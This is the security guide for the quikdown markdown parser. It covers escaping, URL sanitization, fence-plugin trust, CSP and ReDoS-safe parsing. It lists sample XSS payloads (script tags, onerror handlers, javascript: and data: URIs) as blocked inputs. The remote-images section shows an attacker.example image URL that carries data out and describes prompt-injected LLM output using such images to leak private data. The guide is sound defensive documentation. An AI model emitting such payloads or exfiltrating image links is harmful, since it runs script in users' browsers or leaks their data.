# Security Guide

## Overview

quikdown is designed with security as a primary concern. This document explains our security model, design choices, and best practices for safe usage.

## Security Contract

What the parser guarantees, by configuration. "Safe to insert" means the returned string can be assigned to `innerHTML` (or React's `dangerouslySetInnerHTML`) without creating script execution from the markdown input.

| Configuration | Raw HTML in markdown | URLs in links and images | Images | Safe to insert untrusted markdown? |
|---|---|---|---|---|
| **Defaults** | Escaped | `javascript:`, `vbscript:` and non-image `data:` become `#` | `<img>` emitted; the browser fetches `src` | **Yes** for script execution. Remote images can still be loaded — see [Remote images](#remote-images-allow_images). |
| `allow_images: false` | Escaped | Same as defaults | Rendered as links; nothing is fetched | **Yes**, and no implicit network requests. Recommended for LLM / agent output. |
| `allow_unsafe_urls: true` | Escaped | Not checked | `<img>` emitted | **No** — `javascript:` links execute on click. Trusted input only. |
| `allow_unsafe_html: [tags]` | Listed tags pass through with `on*` attributes stripped and URL attributes sanitized; all others escaped | Same as defaults | Same as defaults | Depends on the tags you list. |
| `allow_unsafe_html: true` | Passed through unchanged | Same as defaults | Same as defaults | **No.** Trusted input only. |
| `fence_plugin` set | Escaped outside fences; **the plugin's return value is inserted as-is** | Same as defaults | Same as defaults | Only if the plugin escapes or sanitizes what it returns. |

The same rules apply to `quikdown_bd` (it calls the same parser). The editor (`quikdown/edit`) adds its own trust boundaries, described under [Editor Security Considerations](#editor-security-considerations).

These behaviours are covered by `tests/quikdown_security.test.js` and `tests/quikdown_downstream_contract.test.js`; changing them is treated as a breaking change.

## Core Security Principles

### 1. Escape by Default

**All HTML in markdown input is escaped**, preventing XSS attacks:

```javascript
const markdown = '<script>alert("XSS")</script> Hello **world**';
const html = quikdown(markdown);
// Output: <p>&lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt; Hello <strong class="quikdown-strong">world</strong></p>
```

### 2. No HTML Passthrough

quikdown does **not** allow raw HTML to pass through by default. This is an intentional security decision.

**Why?**
- Prevents XSS attacks
- Eliminates stored XSS vulnerabilities
- Reduces security audit complexity
- Makes the parser safe for untrusted input

To let some HTML through, pass a tag list to `allow_unsafe_html` (see [HTML Whitelist Mode](#html-whitelist-mode-allow_unsafe_html)). `allow_unsafe_html: true` passes all HTML through and is only for trusted input.

### 3. Trusted HTML via Fence Plugins

When you need to render trusted HTML, use the fence plugin system:

```javascript
const trustedHtmlPlugin = {
  render: (content, lang) => {
    // Only allow HTML from explicitly marked blocks
    if (lang === 'html-render' && isSourceTrusted()) {
      return content; // Return raw HTML
    }
    return undefined; // Fall back to escaping
  }
};

const html = quikdown(markdown, { 
  fence_plugin: trustedHtmlPlugin 
});
```

This approach makes trust **explicit and granular**.

## HTML Handling Strategies

### Strategy 1: Never Trust (Recommended)

The safest approach - all HTML is always escaped:

```javascript
// Safe for any user input
const html = quikdown(untrustedMarkdown);
```

### Strategy 2: Trusted Fence Blocks

Allow HTML only in specially marked fence blocks:

````markdown
Regular text with <script>escaped HTML</script>

```html-render
<div class="custom-widget">
  <!-- This HTML will be rendered if the plugin allows it -->
  <button onclick="doSomething()">Click me</button>
</div>
```
````

### Strategy 3: Server-Side Sanitization

If you need arbitrary inline HTML from untrusted input, sanitize it server-side, then parse with HTML passthrough on:

```javascript
// Server-side
const sanitized = DOMPurify.sanitize(userInput);
const markdown = preprocessToMarkdown(sanitized);
const html = quikdown(markdown, { allow_unsafe_html: true });
```

## XSS Prevention

### Attack Vectors Prevented

1. **Script Tag Injection**
   ```markdown
   <script>alert('XSS')</script>
   <!-- Rendered as: &lt;script&gt;alert(&#39;XSS&#39;)&lt;/script&gt; -->
   ```

2. **Event Handler Injection**
   ```markdown
   <img onerror="alert('XSS')" src="x">
   <!-- Rendered as: &lt;img onerror=&quot;alert(&#39;XSS&#39;)&quot; src=&quot;x&quot;&gt; -->
   ```

3. **JavaScript URLs**
   ```markdown
   [Click me](javascript:alert('XSS'))
   <!-- Rendered as: <a href="#">Click me</a> -->
   ```

4. **Data URI Attacks**
   ```markdown
   ![](data:text/html,<script>alert('XSS')</script>)
   <!-- Blocked — non-image data: URIs are replaced with # -->
   ```

### URL Sanitization

quikdown includes built-in URL sanitization via `sanitizeUrl()`. All URLs in links and images are checked against a blocklist of dangerous protocols:

- `javascript:` URLs are replaced with `#`
- `vbscript:` URLs are replaced with `#`
- `data:` URLs are replaced with `#` (except `data:image/*`, which is allowed)

URLs that contain balanced parentheses, such as `https://en.wikipedia.org/wiki/Foo_(bar)` or `javascript:alert(1)`, are read whole before being checked (v1.2.23+).

### Character references

`&amp;`, `&copy;`, `&#169;` and `&#xA9;` in the markdown show as the character (`&`, `©`), as in CommonMark and on GitHub (v1.3.4+). quikdown leaves an `&` that starts something shaped like a reference unescaped, and the browser decodes it. Every other `&` is escaped, so `AT&T` and `a & b` are unaffected, and an unknown name such as `&bogus;` shows as typed.

This does not let HTML through. A browser decodes a reference in text to a character, never to a tag: `&lt;script&gt;` displays the text `<script>`. The one place a reference can change meaning is a URL (`&#106;avascript:` is `javascript:`), and `sanitizeUrl()` decodes references before it checks the scheme, so those URLs are replaced with `#`.

To show references literally:

- in one place: put them in code (`` `&amp;` ``) or escape the ampersand (`\&amp;`);
- everywhere: pass `decode_entities: false`. References then display as they did before v1.3.4: `&amp;` displays as "&amp;".

`quikdown_bd.toMarkdown()` writes `\&` where text would otherwise read back as a reference. Given the same `allow_unsafe_html` as the render, it also writes `\<` where text would read back as a tag, so text such as `<b>` that came from `&lt;b&gt;` stays text after an edit. The editor passes its HTML mode automatically.

### Dollar math (`inline_math`, `display_math`)

Math is off by default (v1.3.8+). With it on, quikdown does not typeset anything: it marks the TeX up for MathJax or KaTeX, and the TeX is HTML-escaped like code, so `$<script>…</script>$` shows as text. Math is not looked for in link destinations, bare URLs or HTML tags, so a `$` in a URL or an attribute is never turned into markup.

The typesetter is where TeX can do more. The editor runs MathJax with its `ui/safe` extension, in the CDN build and the standalone bundle: `\href` only makes `http` and `https` links, and TeX cannot set unsafe classes, ids or styles. The allowed protocols are set in full in quikdown's MathJax configuration, because MathJax's own default list also allows `file:`. If a MathJax is already on the page, the editor uses it as it is, with the host's configuration. If you typeset quikdown's math with your own MathJax or KaTeX, configure the same limits there (KaTeX's `trust: false`, the default, does this). With `allowExternalFetch: false` the editor never fetches MathJax from a CDN; it uses a MathJax already on the page.

### Remote images (`allow_images`)

Escaping and URL sanitization stop script execution, but a markdown image is still an instruction to the browser: `![](https://attacker.example/p.png?d=...)` is fetched the moment the HTML is inserted. When the markdown comes from an LLM or agent that has seen private data, a prompt-injected response can use that request to send the data out, and any remote image lets its host see who viewed the content.

Set `allow_images: false` to close this channel. Images are rendered as ordinary links, so nothing is requested unless the reader clicks:

```javascript
quikdown(agentOutput, { allow_images: false });
```

Alternatively, keep images and restrict where they can load from with a Content Security Policy (`img-src 'self' data:`).

## Fence Plugin Security

### Plugin Responsibilities

When you write a fence plugin, YOU are responsible for security:

```javascript
// UNSAFE - Don't do this with untrusted input!
const unsafePlugin = {
  render: (content, lang) => {
    return content; // Returns raw, unescaped HTML
  }
};

// SAFER - Validate and sanitize
const saferPlugin = {
  render: (content, lang) => {
    if (lang === 'mermaid') {
      // Mermaid handles its own escaping
      return `<div class="mermaid">${escapeHtml(content)}</div>`;
    }
    return undefined;
  }
};

// SAFEST - Use established libraries
const safestPlugin = {
  render: (content, lang) => {
    if (lang === 'html-preview') {
      // Use DOMPurify or similar
      return DOMPurify.sanitize(content, {
        ALLOWED_TAGS: ['div', 'span', 'p', 'a'],
        ALLOWED_ATTR: ['class', 'href']
      });
    }
    return undefined;
  }
};
```

### Plugin Best Practices

1. **Validate language identifiers** - Only handle expected languages
2. **Escape by default** - When in doubt, escape HTML
3. **Use allowlists** - Only allow known-safe constructs
4. **Sanitize output** - Use libraries like DOMPurify
5. **Document trust requirements** - Make it clear what input is expected

## Content Security Policy (CSP)

Use CSP headers to add defense-in-depth:

```html
<meta http-equiv="Content-Security-Policy" 
      content="default-src 'self'; 
               script-src 'self'; 
               style-src 'self' 'unsafe-inline';">
```

Note: `unsafe-inline` for styles is needed if using `inline_styles: true`.

## Safe Usage Patterns

### Pattern 1: User Comments

```javascript
// Safe for user-generated content
function renderComment(userMarkdown) {
  return quikdown(userMarkdown, {
    inline_styles: false  // Use CSS classes
  });
}
```

### Pattern 2: Admin Content with Widgets

```javascript
// Admin users can embed widgets
function renderAdminContent(markdown, isAdmin) {
  const options = {};
  
  if (isAdmin) {
    options.fence_plugin = {
      render: (content, lang) => {
        if (lang === 'widget') {
          return renderWidget(JSON.parse(content));
        }
      }
    };
  }
  
  return quikdown(markdown, options);
}
```

### Pattern 3: Mixed Trust Levels

```javascript
// Different trust for different parts
function renderMixedContent(markdown, trustMap) {
  return quikdown(markdown, {
    fence_plugin: {
      render: (content, lang) => {
        const trust = trustMap[lang];
        if (trust === 'full') {
          return content; // Full trust
        } else if (trust === 'sanitized') {
          return DOMPurify.sanitize(content);
        }
        return undefined; // Default escaping
      }
    }
  });
}
```

## Security Checklist

Before deploying quikdown:

- [ ] **Never pass untrusted HTML** to fence plugins without sanitization
- [ ] **Use CSP headers** for defense-in-depth
- [ ] **Validate plugin output** if accepting third-party plugins
- [ ] **Escape plugin errors** - Don't display raw error messages
- [ ] **Update regularly** - Keep quikdown updated for security fixes
- [ ] **Audit fence plugins** - Review all custom plugin code
- [ ] **Test with malicious input** - Try XSS payloads in testing
- [ ] **Use HTTPS** - Prevent MITM attacks on delivered content
- [ ] **Decide on remote images** - set `allow_images: false` (or a CSP `img-src`) when rendering LLM output or other untrusted markdown
- [ ] **Review URL sanitization** settings (built-in `sanitizeUrl()` blocks `javascript:`, `vbscript:`, and non-image `data:` URIs by default)

## Reporting Security Issues

If you discover a security vulnerability:

1. **DO NOT** open a public issue
2. Email security details to deftio@deftio.com
3. Include:
   - Description of the vulnerability
   - Steps to reproduce
   - Potential impact
   - Suggested fix (if any)

## Static Analysis & ReDoS Prevention

quikdown enforces automated security scanning in its build pipeline:

- **ESLint + [eslint-plugin-security](https://www.npmjs.com/package/eslint-plugin-security)** runs on every build (`npm run build` starts with `npm run lint`)
- The `security/detect-unsafe-regex` and `security/detect-non-literal-regexp` rules are set to **error** level, meaning the build fails if a regex with catastrophic backtracking risk or a dynamic `new RegExp()` is introduced
- CI (GitHub Actions) runs the same pipeline, so security regressions block PRs

### ReDoS-safe patterns

All line-classification logic (HR detection, fence tracking, block categorization) uses **linear-scan functions** instead of regex where nested quantifiers would be needed. These shared utilities live in `src/quikdown_classify.js` and are consumed by both the main parser and the editor, ensuring a single source of truth with zero backtracking risk.

For example, CommonMark HR detection (`---`, `***`, `_ _ _`, etc.) uses an O(n) character scan rather than the traditional `/^[-_*](\s*[-_*]){2,}\s*$/` pattern, which is vulnerable to catastrophic backtracking on adversarial input like `"- " * 1000 + "x"`.

The dollar-math code is linear: an inline span cannot contain `$`, so each start scans to the next `$` or line end once. Display blocks are found by a line scanner (`scanDisplayMath` in `src/quikdown_classify.js`) rather than a regex. The inline pattern carries a reviewed `detect-unsafe-regex` suppression with that reasoning in the source, and `tests/quikdown_math.test.js` times 20,000-character runs of dollars and unmatched delimiters.

### Current scan status

| Check | Status |
|---|---|
| `security/detect-unsafe-regex` | 0 findings (error level) |
| `security/detect-non-literal-regexp` | 0 findings (error level) |
| `security/detect-object-injection` | disabled (false positives on parser array iteration) |
| All other `eslint-plugin-security` rules | 0 findings (warn level) |

## HTML Whitelist Mode (`allow_unsafe_html`)

When `allow_unsafe_html` is set to an array of tag names or an object, quikdown operates in **whitelist mode**:

- Listed tags pass through with their attributes intact
- All `on*` event handler attributes are stripped
- URL attributes (`href`, `src`, `action`, `formaction`, `xlink:href`) are sanitized to block `javascript:`, `vbscript:`, and non-image `data:` URIs
- Non-whitelisted tags are escaped as normal
- HTML comments (`<!-- … -->`) pass through. Since v1.3.5 only a comment that a browser ends at the same `-->` is passed: forms a browser ends earlier (`--!>`, `<!-->`, `<!--->`) are escaped as text, because the HTML after that point would otherwise run
- In link and image values (alt text, `src`, `href`, `title`), whitelisted tags cannot add attributes: alt text is reduced to plain text and the values are escaped before they are written into the attribute (v1.3.4+)

**HTML blocks (v1.3.4+).** In whitelist mode and with `true`, a line that starts at column 0 with a block-level tag (`<p`, `<div`, `<details`, `<table`, `<h1>`, …, or the closing form) begins an HTML block that runs to the next blank line, as in CommonMark. A line holding only one complete tag (`<picture>`, `<img …>`) does the same after a blank line. Blocks are not wrapped in `<p>`, and their lines are not read as headings, lists or indented code. Inline markdown (`**bold**`, links) still applies on those lines. `<pre>`, `<script>`, `<style>`, `<textarea>` and `<!-- -->` stay raw up to their closing marker (a comment block also ends at `--!>`, as in browsers). In whitelist mode only whitelisted tags can start a block; everything else was escaped first.

**Note:** `style` attributes pass through on whitelisted tags. If your threat model requires blocking inline styles (e.g., CSS exfiltration or UI redress attacks), strip `style` attributes in a post-processing step or use a dedicated HTML sanitizer like DOMPurify after quikdown.

```javascript
// Whitelist mode — style attributes pass through
quikdown('<div style="color:red">text</div>', {
  allow_unsafe_html: ['div']
});
// → <div style="color:red">text</div>
```

## Editor Security Considerations

### Contenteditable Preview Trust Boundary

When the editor is in `split` or `preview` mode, the preview pane uses `contentEditable="true"`. The rendered HTML from the bidirectional parser is inserted via `innerHTML`. This means:

- **Fence plugin output is trusted** — plugins return raw HTML that is inserted directly into the editable preview. Only use plugins you control.
- **Built-in fence renderers** (Mermaid, MathJax, SVG, HTML, GeoJSON, STL) load third-party scripts from CDNs. The editor marks these blocks as `contentEditable="false"` to prevent editing, but the rendered content runs in the page context.
- **`data-qd-source` attributes** store the original fence source for roundtrip. The rich-copy handler sanitizes this content (stripping `<script>` tags and `on*` attributes) before processing.

**Recommendation:** Do not load untrusted markdown into the editor if fence rendering is enabled. Use `enableComplexFences: false` to disable all built-in renderers when editing untrusted content.

### Custom Fence Trust Model

The `customFences` option maps language tags to render functions:

```javascript
new QuikdownEditor(container, {
    customFences: {
        'chart': (code, lang) => renderChart(code)
    }
});
```

Custom fence functions receive raw fence content and return HTML that is inserted directly into the preview. **There is no sanitization of custom fence output.** The caller is responsible for escaping or sanitizing as needed. Treat custom fences the same as a fence plugin — only register renderers you trust.

## Future Security Enhancements

Planned security improvements:

1. **Configurable URL Allowlist** - Only allow specific URL schemes
2. **Plugin Sandboxing** - Optional plugin output validation
3. **Security Headers Helper** - Generate recommended CSP headers
4. **Built-in DOMPurify Integration** - Optional HTML sanitization

## Summary

quikdown's security model:

1. **Safe by default** - No XSS without explicit opt-in
2. **Explicit trust** - HTML renders only with an opt-in: a tag whitelist, `allow_unsafe_html: true`, or a fence plugin
3. **Granular control** - Trust specific blocks, not everything
4. **Developer responsibility** - Plugins must handle security
5. **Defense in depth** - Use with CSP and sanitization
6. **Automated enforcement** - Security lint at error level in CI

When in doubt, **don't trust the input**. The safest quikdown is one that never uses fence plugins with untrusted content.